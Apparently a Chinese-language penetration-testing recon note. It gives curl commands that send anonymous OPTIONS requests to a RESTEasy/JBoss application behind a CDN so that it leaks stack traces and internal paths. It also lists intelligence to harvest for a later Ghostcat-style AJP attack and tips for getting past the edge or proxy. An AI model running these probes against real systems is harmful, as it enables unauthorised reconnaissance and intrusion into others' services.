# 前置
- 目标为 RESTEasy + JBoss EAP（常配 AJP → Apache/mod_cluster）应用，前置 Azion/CDN
- 零 Cookie / 零 Authorization / 零 body
- 该端点正常 GET 返回业务 JSON（本例为构建版本信息）

# 1) 一击定性：匿名 OPTIONS 触发 DefaultOptionsMethodException 并回显自研异常全文
curl -sk --noproxy '*' --resolve <HOST>:443:<EDGE_IP> \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" \
  -X OPTIONS -D hdr -o body \
  "https://<HOST>/fec-web/emprest/app/version"
判据（全部满足才成立）：
- HTTP 412（部分环境 500），content-type: */*，Content-Length 约 4300
- body 以 !!<org>.arqrefcore.excecao.mensagem.MessageDefault 开头（自研异常序列化对象）
- 含 categoriaErro "Internal Server Error - Erro Sistema"、codigoErro '500'
- informacoesAdicionais 里含：
  org.jboss.resteasy.spi.DefaultOptionsMethodException: No resource method found for options...
  org.jboss.resteasy.core.registry.Segment.match(...)
  <org>.filter.FilterCommandInjection.doFilter(FilterCommandInjection.java:55)
  org.apache.coyote.ajp.AjpProcessor.process(AjpProcessor.java:490)
  java.lang.Thread.run(...)

# 2) 对照：GET 同 URL 走正常分支
curl -sk --noproxy '*' -A "<Chrome UA>" \
  "https://<HOST>/fec-web/emprest/app/version"
判据：200 + application/json，含 artifactId/version 与内部绝对路径
（如 /usr/java/jdk1.8.0_91/jre、/opt/integracao_continua/tool_home/apache-maven-3.5.4）
→ 证明 OPTIONS 的异常体来自应用层，不是 WAF/边缘通用页。

# 可继续提取的情报
- 内部包名/类名 → 反推框架版本与自研过滤器（如命令注入过滤器的存在）
- AJP 帧 + modcluster → 判断前置 Apache/JBoss 拓扑，为后续 AJP Ghostcat 类思路做准备
- JDK/maven 绝对路径 → 部署方式与构建流水线

# 失败时的常见原因
- OPTIONS 返回 200 + Allow 头或 405 且 body 为通用页 → 边缘/网关提前处理了 OPTIONS，异常分支未触发
  （换一个匿名 REST 端点，或直连源站/换 Host）
- HTTP/2 下 framing error / 连接重置 → 加 --http1.1
- 走代理拿到代理页 → --noproxy '*'
- 边缘按 SNI 路由 → --resolve <HOST>:443:<EDGE_IP>